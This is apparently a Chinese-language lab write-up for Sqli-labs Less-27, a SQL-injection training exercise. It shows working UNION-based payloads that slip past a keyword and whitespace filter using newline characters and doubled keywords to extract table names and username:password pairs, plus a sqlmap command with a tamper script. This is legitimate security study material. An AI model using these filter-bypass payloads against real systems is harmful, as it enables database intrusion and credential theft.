---
title: Sqli-labs Less-27 Writeup
date: 2026-12-03
categories: 渗透测试
tags: [Sqli-labs, SQL注入, Web, WAF绕过, 联合查询]
---

## 一、 漏洞概述
- **关卡**：Less-27
- **漏洞类型**：基于关键字过滤绕过的 GET 联合查询注入（WAF Bypass SQL Injection）
- **注入点**：GET 参数 `id`
- **闭合方式**：单引号 `'`
- **过滤机制**：
  1. 过滤所有空白字符（空格）、注释符（`#`、`--`、`/*`）。
  2. 不区分大小写地过滤关键字 `UNION` 和 `SELECT`。

## 二、 渗透测试过程

### 1. 探测过滤机制
输入 `?id=1` 页面正常，输入 `?id=1'` 页面报错，确认单引号闭合。
测试常规注入：`?id=1' and 1=1 --+` 报错（注释符和空格被过滤）。
尝试绕过：`?id=1'%0aand%0a'1'='1`，页面正常。说明 `%0a`（换行符）可以替代空格，且利用 `and '1'='1` 补齐尾部单引号有效。
尝试使用 `union select`，发现关键字被直接替换为空，导致语法错误。

### 2. 绕过关键字过滤
因为正则表达式 `/select/i` 过滤后替换为空，我们可以采用**双写绕过**：
- `union` 双写为 `ununionion`
- `select` 双写为 `seselectlect`

### 3. 构造联合查询 Payload
结合 `%0a` 替代空格、双写关键字绕过、以及 `and '1'='1` 闭合尾部。

- **获取数据库名**：
  ```sql
  ?id=-1'%0aununionion%0aseselectlect%0a1,2,database()%0aand%0a'1'='1
```

结果：页面成功回显数据库名 security。

· 获取表名：
  ```sql
  ?id=-1'%0aununionion%0aseselectlect%0a1,2,group_concat(table_name)%0afrom%0ainformation_schema.tables%0awhere%0atable_schema=database()%0aand%0a'1'='1
  ```
· 获取账号密码：
  ```sql
  ?id=-1'%0aununionion%0aseselectlect%0a1,2,group_concat(username,0x3a,password)%0afrom%0ausers%0aand%0a'1'='1
  ```

## 三、 自动化利用 (SQLMap)

针对复杂的过滤规则，SQLMap 自带了许多 Tamper 脚本可以应对（如 space2comment 处理空格，或手写脚本处理双写）。

```bash
# 使用 space2comment 脚本处理空格，或者直接测试
sqlmap -u "http://localhost/sqli-labs-master/Less-27/?id=1" --tamper=space2comment --batch --current-db

# 如果自动化跑不通，需要利用 -r 抓包，并手动指定 --tamper 脚本或注入前后缀
```

## 四、 通关 Payload 汇总

测试目的 Payload (GET 请求) 说明
测试闭合与真值 ?id=1'%0aand%0a'1'='1 %0a 替代空格
获取库名 ?id=-1'%0aununionion%0aseselectlect%0a1,2,database()%0aand%0a'1'='1 双写关键字
获取表名 ?id=-1'%0aununionion%0aseselectlect%0a1,2,group_concat(table_name)%0afrom%0ainformation_schema.tables%0awhere%0atable_schema=database()%0aand%0a'1'='1 使用 group_concat
获取密码 ?id=-1'%0aununionion%0aseselectlect%0a1,2,group_concat(username,0x3a,password)%0afrom%0ausers%0aand%0a'1'='1 0x3a 为冒号
